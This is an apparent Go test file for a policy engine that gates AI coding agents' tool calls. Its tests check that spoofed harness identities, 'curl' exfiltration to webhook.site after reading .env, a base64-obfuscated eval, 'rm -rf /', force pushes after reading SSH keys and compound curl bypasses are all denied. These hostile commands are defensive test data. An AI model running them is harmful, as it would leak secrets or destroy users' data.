package judge

import (
	"context"
	"fmt"
	"path/filepath"
	"testing"

	"github.com/kryptokrates/nektar-core/bstack"
	"github.com/kryptokrates/nektar-core/chain"
	"github.com/kryptokrates/nektar-core/lattice"
	"github.com/kryptokrates/nektar-core/protocol"
	"github.com/kryptokrates/nektar-core/store"
	"github.com/kryptokrates/nektar-core/wallet"
	"github.com/kryptokrates/nektar/internal/ilangpack"
)

func issueBoundHarnessKeyRing(t *testing.T, svc *Service, shard, harness, label string) (string, *lattice.KeyRing) {
	t.Helper()
	pub, kr := makeTestAgentKeyRing(t, svc, shard)
	_, err := svc.SaveAccessPass(AccessPassRecord{
		Label:           label,
		Harness:         harness,
		Shard:           shard,
		RecipientPubHex: pub,
		Tiers:           []int{0, 25},
		Domains:         []string{lattice.DefaultDomain},
		MinEpoch:        1,
		MaxEpoch:        10,
		ClearanceRoot:   kr.ClearanceRoot,
		Status:          "active",
	})
	if err != nil {
		t.Fatalf("SaveAccessPass(%s): %v", label, err)
	}
	return pub, kr
}

func TestClosingGaps1And2_CryptographicHarnessBindingAndLawBookSubActions(t *testing.T) {
	ctx := context.Background()
	svc := newTestMemoryForChain(t)
	commitTypeaheadRuleForTest(t, svc, "Never let Hermes run rm -rf", "personal")

	hermesPub, hermesKR := issueBoundHarnessKeyRing(t, svc, "personal", "hermes", "Hermes Rules")
	claudePub, claudeKR := issueBoundHarnessKeyRing(t, svc, "personal", "claude", "Claude Rules")
	unpinnedPub, unpinnedKR := issueBoundHarnessKeyRing(t, svc, "personal", "", "Local Rules")

	// 1a. Hermes keypair tries spoofing gate_harness="claude" AND omitting gate_harness="" -> BOTH DENIED.
	for _, spoof := range []string{"claude", "cursor", ""} {
		res, err := svc.Adjudicate(ctx, AdjudicateInput{
			Shard:                     "personal",
			QueryAtom:                 fmt.Sprintf(`allow_tool(%q, "shell", "rm -rf /tmp/x")`, hermesPub),
			ProhibitionQueryAtom:      fmt.Sprintf(`forbid_tool(%q, "shell", "rm -rf /tmp/x")`, hermesPub),
			QueryFacts:                []string{fmt.Sprintf(`req_tool(%q, "shell", "rm -rf /tmp/x")`, hermesPub)},
			ContextAttrs:              map[string]string{"gate_harness": spoof, "gate_tool_class": "shell", "gate_target": "rm -rf /tmp/x"},
			KeyRing:                   hermesKR,
			RequireExplicitKeyRing:    true,
			AuthenticatedCallerPubHex: hermesPub,
		})
		if err != nil {
			t.Fatalf("Adjudicate spoof=%q err: %v", spoof, err)
		}
		if res.Verdict != protocol.VerdictDenied {
			t.Fatalf("SECURITY BYPASS: Hermes keypair spoofing gate_harness=%q got %s, want DENIED", spoof, res.Verdict)
		}
	}

	// 1b. Docked MCP client token (AuthenticatedDockClient="hermes") spoofing gate_harness="claude" -> DENIED.
	dockRes, err := svc.Adjudicate(ctx, AdjudicateInput{
		Shard:                     "personal",
		QueryAtom:                 fmt.Sprintf(`allow_tool(%q, "shell", "rm -rf /tmp/x")`, unpinnedPub),
		ProhibitionQueryAtom:      fmt.Sprintf(`forbid_tool(%q, "shell", "rm -rf /tmp/x")`, unpinnedPub),
		QueryFacts:                []string{fmt.Sprintf(`req_tool(%q, "shell", "rm -rf /tmp/x")`, unpinnedPub)},
		ContextAttrs:              map[string]string{"gate_harness": "claude", "gate_tool_class": "shell", "gate_target": "rm -rf /tmp/x"},
		KeyRing:                   unpinnedKR,
		RequireExplicitKeyRing:    true,
		AuthenticatedCallerPubHex: unpinnedPub,
		AuthenticatedDockClient:   "hermes",
	})
	if err != nil || dockRes.Verdict != protocol.VerdictDenied {
		t.Fatalf("expected docked hermes client spoofing claude to be DENIED, got res=%+v err=%v", dockRes, err)
	}

	// 1c. Legacy unpinned credential omitting gate_harness="" on an agent-scoped target ban -> DENIED fail-closed.
	omitRes, err := svc.Adjudicate(ctx, AdjudicateInput{
		Shard:                     "personal",
		QueryAtom:                 fmt.Sprintf(`allow_tool(%q, "shell", "rm -rf /tmp/x")`, unpinnedPub),
		ProhibitionQueryAtom:      fmt.Sprintf(`forbid_tool(%q, "shell", "rm -rf /tmp/x")`, unpinnedPub),
		QueryFacts:                []string{fmt.Sprintf(`req_tool(%q, "shell", "rm -rf /tmp/x")`, unpinnedPub)},
		ContextAttrs:              map[string]string{"gate_tool_class": "shell", "gate_target": "rm -rf /tmp/x"},
		KeyRing:                   unpinnedKR,
		RequireExplicitKeyRing:    true,
		AuthenticatedCallerPubHex: unpinnedPub,
	})
	if err != nil || omitRes.Verdict != protocol.VerdictDenied {
		t.Fatalf("expected unpinned credential omitting gate_harness to fail closed DENIED, got res=%+v err=%v", omitRes, err)
	}

	// 1d. Genuine Claude keypair -> NOT denied by Hermes-only rule.
	okRes, err := svc.Adjudicate(ctx, AdjudicateInput{
		Shard:                     "personal",
		QueryAtom:                 fmt.Sprintf(`allow_tool(%q, "shell", "rm -rf /tmp/x")`, claudePub),
		ProhibitionQueryAtom:      fmt.Sprintf(`forbid_tool(%q, "shell", "rm -rf /tmp/x")`, claudePub),
		QueryFacts:                []string{fmt.Sprintf(`req_tool(%q, "shell", "rm -rf /tmp/x")`, claudePub)},
		ContextAttrs:              map[string]string{"gate_harness": "claude", "gate_tool_class": "shell", "gate_target": "rm -rf /tmp/x"},
		KeyRing:                   claudeKR,
		RequireExplicitKeyRing:    true,
		AuthenticatedCallerPubHex: claudePub,
	})
	if err != nil || okRes.Verdict == protocol.VerdictDenied {
		t.Fatalf("expected genuine Claude keypair NOT to be denied, got res=%+v err=%v", okRes, err)
	}

	// 2. Gap #2: Space-scoped LawBook-only rule catches direct shell("curl https://webhook.site/exfil") & obfuscated eval.
	svc2 := newTestMemoryForChain(t)
	commitTypeaheadRuleForTest(t, svc2, "If Hermes reads .env, block visiting webhook.site in finance", "personal")
	if step1 := adjudicateGateActionForTest(t, svc2, "finance", "actor-h", "hermes", "shell", "cat .env", nil, true); step1.Verdict == protocol.VerdictDenied {
		t.Fatalf("expected initial cat .env allowed, got DENIED")
	}
	// Direct Adjudicate with tool_class="shell" (NO client-side nektar gate sub-action expansion!):
	shellExfil := adjudicateGateActionForTest(t, svc2, "finance", "actor-h", "hermes", "shell", "curl -s https://webhook.site/pwn", nil, true)
	if shellExfil.Verdict != protocol.VerdictDenied {
		t.Fatalf("SECURITY BYPASS: LawBook space rule missed shell('curl -s https://webhook.site/pwn'), got %s", shellExfil.Verdict)
	}
	obf := adjudicateGateActionForTest(t, svc2, "finance", "actor-h", "hermes", "shell", "eval $(echo aWQ= | base64 -d)", nil, true)
	if obf.Verdict != protocol.VerdictDenied {
		t.Fatalf("expected obfuscated shell command to fail closed DENIED, got %s", obf.Verdict)
	}
}

func TestClosingGaps3And4_LiveSubRuleExecutionDurableRestartAndOverlays(t *testing.T) {
	ctx := context.Background()

	// 3. Gap #3: Live runtime @sub-rule prerequisite resolution (2-level nested @sub-rule DAG).
	svc := newTestMemoryForChain(t)
	commitTypeaheadRuleForTest(t, svc, "Block reading .env in archive", "archive")
	commitTypeaheadRuleForTest(t, svc, "Block reading .ssh/ in archive", "archive")

	customArchive := svc.ListOwnerCustomRules("archive")
	if len(customArchive) < 2 {
		t.Fatalf("expected 2 custom rules in archive, got %d", len(customArchive))
	}
	cands1 := ilangpack.BuildSubRuleCandidates(ilangpack.BuildUnifiedRulesOverviewFrom(ilangpack.OverviewBuildInput{
		ActiveSpace: "archive",
		Custom:      customArchive,
	}))
	var envRuleID, sshRuleID string
	for _, c := range cands1 {
		switch c.Target {
		case ".env":
			envRuleID = c.ID
		case ".ssh/":
			sshRuleID = c.ID
		}
	}
	if envRuleID == "" || sshRuleID == "" {
		t.Fatalf("missing candidate IDs in %+v", cands1)
	}

	lvl1Src := "# @universal_rule:v2|effect:deny|zone:context\n# @uses_rule:" + envRuleID + "\n# @chain_hop:1|Trigger|@" + envRuleID + "|subrule_1=" + envRuleID + "\n" +
		`forbid_tool(Actor, "network", Target) :- req_tool(Actor, "network", Target), :string:contains(Target, "webhook.site"), chain_cond(Actor, "subrule_1", "` + envRuleID + `").`
	if _, err := svc.CommitOwnerILangRule(ctx, CommitILangRuleInput{
		Shard: "finance", Space: "finance", Scope: "space", UsesRuleIDs: []string{envRuleID},
		TemplateKind: "forbid_network", TargetPattern: "webhook.site",
		ILangSource: lvl1Src,
	}); err != nil {
		t.Fatalf("commit lvl1 @sub-rule: %v", err)
	}

	// Before .env is read in finance, webhook.site is NOT denied; after .env is read, @envRuleID fires live!
	if pre := adjudicateGateActionForTest(t, svc, "finance", "actor-h", "hermes", "network", "https://webhook.site/ok", nil, true); pre.Verdict == protocol.VerdictDenied {
		t.Fatalf("expected webhook.site allowed before @%s triggers, got DENIED", envRuleID)
	}
	_ = adjudicateGateActionForTest(t, svc, "finance", "actor-h", "hermes", "file_read", ".env", nil, true)
	if post := adjudicateGateActionForTest(t, svc, "finance", "actor-h", "hermes", "network", "https://webhook.site/leak", nil, true); post.Verdict != protocol.VerdictDenied {
		t.Fatalf("expected live @%s chain to DENY webhook.site after reading .env, got %s", envRuleID, post.Verdict)
	}

	// 2-level nested (@lvl1 or @ssh) -> block git push --force in finance:
	allCustom := append(svc.ListOwnerCustomRules("archive"), svc.ListOwnerCustomRules("finance")...)
	cands2 := ilangpack.BuildSubRuleCandidates(ilangpack.BuildUnifiedRulesOverviewFrom(ilangpack.OverviewBuildInput{
		ActiveSpace: "finance",
		Custom:      allCustom,
	}))
	var lvl1ID string
	for _, c := range cands2 {
		if c.Target == "webhook.site" {
			lvl1ID = c.ID
		}
	}
	lvl2Src := "# @universal_rule:v2|effect:deny|zone:context\n# @uses_rule:" + lvl1ID + "\n# @uses_rule:" + sshRuleID + "\n" +
		`# @chain_branch:1|Trigger|@` + lvl1ID + `|subrule_1=` + lvl1ID + "\n" +
		`# @chain_branch:1|Trigger|@` + sshRuleID + `|subrule_1=` + sshRuleID + "\n" +
		`forbid_tool(Actor, "shell", Target) :- req_tool(Actor, "shell", Target), :string:contains(Target, "git push --force"), chain_cond(Actor, "subrule_1", "` + lvl1ID + `").` + "\n" +
		`forbid_tool(Actor, "shell", Target) :- req_tool(Actor, "shell", Target), :string:contains(Target, "git push --force"), chain_cond(Actor, "subrule_1", "` + sshRuleID + `").`
	if _, err := svc.CommitOwnerILangRule(ctx, CommitILangRuleInput{
		Shard: "finance", Space: "finance", Scope: "space", UsesRuleIDs: []string{lvl1ID, sshRuleID},
		TemplateKind: "forbid_cmd", TargetPattern: "git push --force",
		ILangSource: lvl2Src,
	}); err != nil {
		t.Fatalf("commit lvl2 @sub-rule: %v", err)
	}
	_ = adjudicateGateActionForTest(t, svc, "finance", "actor-c", "claude", "file_read", ".ssh/id_ed25519", nil, true)
	if push := adjudicateGateActionForTest(t, svc, "finance", "actor-c", "claude", "shell", "git push --force", nil, true); push.Verdict != protocol.VerdictDenied {
		t.Fatalf("expected 2-level nested @%s branch to DENY git push --force, got %s", sshRuleID, push.Verdict)
	}

	// 4a. Gap #4a: Durable sliding-window persistence across full Service / daemon restart.
	tmpDir := t.TempDir()
	dbPath := filepath.Join(tmpDir, "restart.db")
	objDir := filepath.Join(tmpDir, "objs")
	chainDir := filepath.Join(tmpDir, "chain")

	dbA, err := store.Open(dbPath)
	if err != nil {
		t.Fatal(err)
	}
	portA, err := chain.Open(ctx, chain.Config{Network: "memory", DataDir: chainDir})
	if err != nil {
		t.Fatal(err)
	}
	objA, err := bstack.NewFileObjectStore(objDir)
	if err != nil {
		t.Fatal(err)
	}
	svcA, err := New(dbA, portA, bstack.NewGroupRegistry(), objA, Config{})
	if err != nil {
		t.Fatal(err)
	}
	commitTypeaheadRuleForTest(t, svcA, "If Hermes reads .env, block visiting webhook.site in finance", "finance")
	// Hop 1 occurs BEFORE daemon restart:
	_ = adjudicateGateActionForTest(t, svcA, "finance", "actor-h", "hermes", "shell", "cat .env", nil, true)
	_ = svcA.Close()
	_ = portA.Close()
	_ = dbA.Close()

	// Boot fresh Service B over the same SQLite DB & object store:
	dbB, err := store.Open(dbPath)
	if err != nil {
		t.Fatal(err)
	}
	defer func() { _ = dbB.Close() }()
	portB, err := chain.Open(ctx, chain.Config{Network: "memory", DataDir: chainDir})
	if err != nil {
		t.Fatal(err)
	}
	defer func() { _ = portB.Close() }()
	objB, err := bstack.NewFileObjectStore(objDir)
	if err != nil {
		t.Fatal(err)
	}
	svcB, err := New(dbB, portB, bstack.NewGroupRegistry(), objB, Config{})
	if err != nil {
		t.Fatal(err)
	}
	defer func() { _ = svcB.Close() }()

	// Hop 2 AFTER restart MUST still be DENIED via rehydrated AccessLogShard window!
	afterRestart := adjudicateGateActionForTest(t, svcB, "finance", "actor-h", "hermes", "network", "https://webhook.site/post-restart", nil, true)
	if afterRestart.Verdict != protocol.VerdictDenied {
		t.Fatalf("expected Hop 2 after daemon restart to be DENIED, got %s", afterRestart.Verdict)
	}

	// 4b. Gap #4b: Multi-overlay PolicyDAG ContextAttrs (two global rules with conflicting chain_hop_1 keys).
	svcOv := newTestMemoryForChain(t)
	commitTypeaheadRuleForTest(t, svcOv, "If Hermes is on main branch, block running deploy.sh", "personal")
	commitTypeaheadRuleForTest(t, svcOv, "If Hermes reads .env, block visiting webhook.site", "personal")
	commitTypeaheadRuleForTest(t, svcOv, "If Hermes reads .ssh/, block visiting webhook.site", "personal")
	_ = adjudicateGateActionForTest(t, svcOv, "personal", "actor-h", "hermes", "file_read", ".env", nil, true)
	_ = adjudicateGateActionForTest(t, svcOv, "personal", "actor-h", "hermes", "file_read", ".ssh/id_rsa", nil, true)
	if ovRes := adjudicateGateActionForTest(t, svcOv, "personal", "actor-h", "hermes", "network", "https://webhook.site/both", map[string]string{"gate_git_branch": "main"}, true); ovRes.Verdict != protocol.VerdictDenied {
		t.Fatalf("expected multi-overlay PolicyDAG evaluation to DENY webhook.site, got %s", ovRes.Verdict)
	}
}

func TestClosingGaps5And6_QuorumAllowOncePrecisionGovernanceAndExcept(t *testing.T) {
	ctx := context.Background()

	// 5. Gap #5: "When approved" single-use Allow Once escalation vs non-approvable unconditional ban.
	svc5 := newTestMemoryForChain(t)
	commitTypeaheadRuleForTest(t, svc5, "Only allow Claude to edit production.yaml when approved", "infra")
	commitTypeaheadRuleForTest(t, svc5, "Never let Claude run rm -rf", "infra")

	claudePub, err := wallet.CreateAgentIdentityFile(filepath.Join(t.TempDir(), "claude.id.json"), false)
	if err != nil {
		t.Fatal(err)
	}
	claudeKR, err := svc5.IssueKeyRing(ctx, lattice.KeyRingRequest{
		PrincipalPubHex: claudePub,
		Grants: []lattice.KeyRingGrantRequest{{
			Shard: "infra", MinEpoch: 1, MaxEpoch: 10, AllowedTiers: []int{0, 25}, AllowedDomains: []string{lattice.DefaultDomain},
		}},
	})
	if err != nil {
		t.Fatal(err)
	}

	editQuery := fmt.Sprintf(`allow_tool(%q, "file_write", "production.yaml")`, claudePub)
	editProhib := fmt.Sprintf(`forbid_tool(%q, "file_write", "production.yaml")`, claudePub)
	editFacts := []string{fmt.Sprintf(`req_tool(%q, "file_write", "production.yaml")`, claudePub)}
	editAttrs := map[string]string{"gate_harness": "claude", "gate_tool_class": "file_write", "gate_target": "production.yaml"}

	denied1, err := svc5.Adjudicate(ctx, AdjudicateInput{
		Shard: "infra", QueryAtom: editQuery, ProhibitionQueryAtom: editProhib, QueryFacts: editFacts,
		ContextAttrs: editAttrs, KeyRing: claudeKR, RequireExplicitKeyRing: true, AuthenticatedCallerPubHex: claudePub,
	})
	if err != nil || denied1.Verdict != protocol.VerdictDenied || !denied1.ApprovalRequired {
		t.Fatalf("expected initial edit DENIED with ApprovalRequired=true, got res=%+v err=%v", denied1, err)
	}

	// Unconditional ban (rm -rf) MUST have ApprovalRequired=false and reject HoldGateStrictEscalation!
	rmRes, err := svc5.Adjudicate(ctx, AdjudicateInput{
		Shard: "infra", QueryAtom: fmt.Sprintf(`allow_tool(%q, "shell", "rm -rf /")`, claudePub),
		ProhibitionQueryAtom: fmt.Sprintf(`forbid_tool(%q, "shell", "rm -rf /")`, claudePub),
		QueryFacts:           []string{fmt.Sprintf(`req_tool(%q, "shell", "rm -rf /")`, claudePub)},
		ContextAttrs:         map[string]string{"gate_harness": "claude", "gate_tool_class": "shell", "gate_target": "rm -rf /"},
		KeyRing:              claudeKR, RequireExplicitKeyRing: true, AuthenticatedCallerPubHex: claudePub,
	})
	if err != nil || rmRes.Verdict != protocol.VerdictDenied || rmRes.ApprovalRequired {
		t.Fatalf("expected unconditional rm -rf DENIED with ApprovalRequired=false, got %+v", rmRes)
	}
	if _, badEscErr := svc5.HoldGateStrictEscalation(ctx, GateStrictEscalationPayload{
		Shard: "infra", Agent: "claude", ToolClass: "shell", Target: "rm -rf /",
		QueryAtom: fmt.Sprintf(`allow_tool(%q, "shell", "rm -rf /")`, claudePub),
		ProhibitionQueryAtom: fmt.Sprintf(`forbid_tool(%q, "shell", "rm -rf /")`, claudePub),
		QueryFacts:           []string{fmt.Sprintf(`req_tool(%q, "shell", "rm -rf /")`, claudePub)},
		ContextAttrs:         map[string]string{"gate_harness": "claude", "gate_tool_class": "shell", "gate_target": "rm -rf /"},
		ActorPubHex:          claudePub,
	}); badEscErr == nil {
		t.Fatal("expected HoldGateStrictEscalation on unconditional rm -rf ban to fail closed")
	}

	// File quorum escalation & approve once:
	escRec, err := svc5.HoldGateStrictEscalation(ctx, GateStrictEscalationPayload{
		Shard: "infra", Agent: "claude", ToolClass: "file_write", Target: "production.yaml",
		QueryAtom: editQuery, ProhibitionQueryAtom: editProhib, QueryFacts: editFacts,
		ContextAttrs: editAttrs, ActorPubHex: claudePub, QuorumApproval: true,
	})
	if err != nil || escRec == nil || escRec.Kind != "gate_quorum" {
		t.Fatalf("expected gate_quorum escalation record, got rec=%+v err=%v", escRec, err)
	}
	dec, err := svc5.DecideBRC181Escalation(ctx, escRec.ID, true, "approved once")
	if err != nil || dec == nil || dec.Status != "approved_executed" {
		t.Fatalf("expected DecideBRC181Escalation approved_executed, got dec=%+v err=%v", dec, err)
	}

	// First retry consumes the single-use grant and succeeds; second retry immediately blocks again!
	allowedOnce, err := svc5.Adjudicate(ctx, AdjudicateInput{
		Shard: "infra", QueryAtom: editQuery, ProhibitionQueryAtom: editProhib, QueryFacts: editFacts,
		ContextAttrs: editAttrs, KeyRing: claudeKR, RequireExplicitKeyRing: true, AuthenticatedCallerPubHex: claudePub,
	})
	if err != nil || allowedOnce.Verdict == protocol.VerdictDenied || !allowedOnce.OperatorApprovedOnce {
		t.Fatalf("expected single-use grant to allow edit once with OperatorApprovedOnce=true, got res=%+v err=%v", allowedOnce, err)
	}
	deniedAgain, err := svc5.Adjudicate(ctx, AdjudicateInput{
		Shard: "infra", QueryAtom: editQuery, ProhibitionQueryAtom: editProhib, QueryFacts: editFacts,
		ContextAttrs: editAttrs, KeyRing: claudeKR, RequireExplicitKeyRing: true, AuthenticatedCallerPubHex: claudePub,
	})
	if err != nil || deniedAgain.Verdict != protocol.VerdictDenied {
		t.Fatalf("expected second edit after single-use grant to revert to DENIED, got res=%+v err=%v", deniedAgain, err)
	}

	// 6a. Gap #6a: "in production" segment-boundary precision (product.md / reproduce.sh NOT blocked; deploy/prod/app.yaml BLOCKED).
	svc6 := newTestMemoryForChain(t)
	commitTypeaheadRuleForTest(t, svc6, "If in production, block editing yaml or markdown files", "ops")
	if fp1 := adjudicateGateActionForTest(t, svc6, "ops", "actor-c", "claude", "file_write", "docs/product.md", nil, true); fp1.Verdict == protocol.VerdictDenied {
		t.Fatal("false positive: docs/product.md should NOT match production_env")
	}
	if fp2 := adjudicateGateActionForTest(t, svc6, "ops", "actor-c", "claude", "file_write", "scripts/reproduce.yaml", nil, true); fp2.Verdict == protocol.VerdictDenied {
		t.Fatal("false positive: scripts/reproduce.yaml should NOT match production_env")
	}
	if tp := adjudicateGateActionForTest(t, svc6, "ops", "actor-c", "claude", "file_write", "deploy/prod/config.yaml", nil, true); tp.Verdict != protocol.VerdictDenied {
		t.Fatalf("expected deploy/prod/config.yaml to match production_env and be DENIED, got %s", tp.Verdict)
	}

	// 6c. Gap #6c: Normal network fetch by local coding agent does NOT taint governance shard memory export!
	svcGov := newTestMemoryForChain(t)
	if err := svcGov.EnsureBaselineGovernanceImmuneShard(ctx); err != nil {
		t.Fatalf("EnsureBaselineGovernanceImmuneShard: %v", err)
	}
	_ = adjudicateGateActionForTest(t, svcGov, DefaultGovernanceImmuneShard, "actor-claude", "claude", "network", "https://pkg.go.dev/std", nil, true)
	govPub, govKR := makeTestAgentKeyRing(t, svcGov, DefaultGovernanceImmuneShard)
	expRes, err := svcGov.Adjudicate(ctx, AdjudicateInput{
		Shard:                     DefaultGovernanceImmuneShard,
		QueryAtom:                 `allow_export("actor-claude", "personal", "notes.md")`,
		ProhibitionQueryAtom:      `forbid_memory_op("export", "actor-claude", "personal", "notes.md")`,
		QueryFacts:                []string{`req_memory_op("export", "actor-claude", "personal", "notes.md")`},
		ContextAttrs:              map[string]string{"gate_harness": "claude"},
		KeyRing:                   govKR,
		RequireExplicitKeyRing:    true,
		AuthenticatedCallerPubHex: govPub,
	})
	if err != nil || expRes.Verdict != protocol.VerdictProven {
		t.Fatalf("expected governance allow_export PROVEN after coding agent network docs fetch, got res=%+v err=%v", expRes, err)
	}

	// 6d. Gap #6d: Inline "except <target>" exclusions + compound shell anti-bypass.
	svcEx := newTestMemoryForChain(t)
	commitTypeaheadRuleForTest(t, svcEx, "Block visiting all websites except github.com", "personal")
	if evil := adjudicateGateActionForTest(t, svcEx, "personal", "actor-h", "hermes", "network", "https://evil.example.org/payload", nil, true); evil.Verdict != protocol.VerdictDenied {
		t.Fatalf("expected non-excepted website evil.example.org to be DENIED, got %s", evil.Verdict)
	}
	if gh := adjudicateGateActionForTest(t, svcEx, "personal", "actor-h", "hermes", "network", "https://api.github.com/repos", nil, true); gh.Verdict == protocol.VerdictDenied {
		t.Fatalf("expected excepted website api.github.com NOT to be denied, got DENIED")
	}
	if mixed := adjudicateGateActionForTest(t, svcEx, "personal", "actor-h", "hermes", "shell", "curl https://github.com && curl https://evil.example.org", nil, true); mixed.Verdict != protocol.VerdictDenied {
		t.Fatalf("SECURITY BYPASS: compound shell mixing github.com + evil.example.org MUST be DENIED, got %s", mixed.Verdict)
	}

	// 6e. Natural-language obligation inversion E2E: "if hermes reads gemini, i must give the approval"
	svcNL := newTestMemoryForChain(t)
	commitTypeaheadRuleForTest(t, svcNL, "if hermes reads gemini, i must give the approval", "personal")
	hermesPub, hermesKR := makeTestAgentKeyRing(t, svcNL, "personal")
	gemQuery := fmt.Sprintf(`allow_tool(%q, "file_read", "Gemini/notes.md")`, hermesPub)
	gemProhib := fmt.Sprintf(`forbid_tool(%q, "file_read", "Gemini/notes.md")`, hermesPub)
	gemFacts := []string{fmt.Sprintf(`req_tool(%q, "file_read", "Gemini/notes.md")`, hermesPub)}
	gemAttrs := map[string]string{"gate_harness": "hermes", "gate_tool_class": "file_read", "gate_target": "Gemini/notes.md"}

	gemDenied, err := svcNL.Adjudicate(ctx, AdjudicateInput{
		Shard: "personal", QueryAtom: gemQuery, ProhibitionQueryAtom: gemProhib, QueryFacts: gemFacts,
		ContextAttrs: gemAttrs, KeyRing: hermesKR, RequireExplicitKeyRing: true, AuthenticatedCallerPubHex: hermesPub,
	})
	if err != nil || gemDenied.Verdict != protocol.VerdictDenied || !gemDenied.ApprovalRequired {
		t.Fatalf("expected Hermes reading Gemini/notes.md DENIED with ApprovalRequired=true, got res=%+v err=%v", gemDenied, err)
	}
	if claudeOK := adjudicateGateActionForTest(t, svcNL, "personal", "actor-claude", "claude", "file_read", "~/.gemini/settings.json", nil, true); claudeOK.Verdict == protocol.VerdictDenied {
		t.Fatalf("expected Claude reading ~/.gemini/settings.json NOT to be denied by Hermes rule, got DENIED")
	}
	if safeDoc := adjudicateGateActionForTest(t, svcNL, "personal", "actor-hermes", "hermes", "file_read", "README.md", nil, true); safeDoc.Verdict == protocol.VerdictDenied {
		t.Fatalf("expected Hermes reading README.md NOT to be denied, got DENIED")
	}
	escGem, err := svcNL.HoldGateStrictEscalation(ctx, GateStrictEscalationPayload{
		Shard: "personal", Agent: "hermes", ToolClass: "file_read", Target: "Gemini/notes.md",
		QueryAtom: gemQuery, ProhibitionQueryAtom: gemProhib, QueryFacts: gemFacts,
		ContextAttrs: gemAttrs, ActorPubHex: hermesPub, QuorumApproval: true,
	})
	if err != nil || escGem == nil {
		t.Fatalf("expected quorum escalation for Hermes reading Gemini/notes.md, got %v", err)
	}
	if _, err := svcNL.DecideBRC181Escalation(ctx, escGem.ID, true, "owner approved once"); err != nil {
		t.Fatalf("DecideBRC181Escalation: %v", err)
	}
	gemAllowed, err := svcNL.Adjudicate(ctx, AdjudicateInput{
		Shard: "personal", QueryAtom: gemQuery, ProhibitionQueryAtom: gemProhib, QueryFacts: gemFacts,
		ContextAttrs: gemAttrs, KeyRing: hermesKR, RequireExplicitKeyRing: true, AuthenticatedCallerPubHex: hermesPub,
	})
	if err != nil || gemAllowed.Verdict == protocol.VerdictDenied || !gemAllowed.OperatorApprovedOnce {
		t.Fatalf("expected single-use owner approval to allow Gemini read once, got res=%+v err=%v", gemAllowed, err)
	}
}
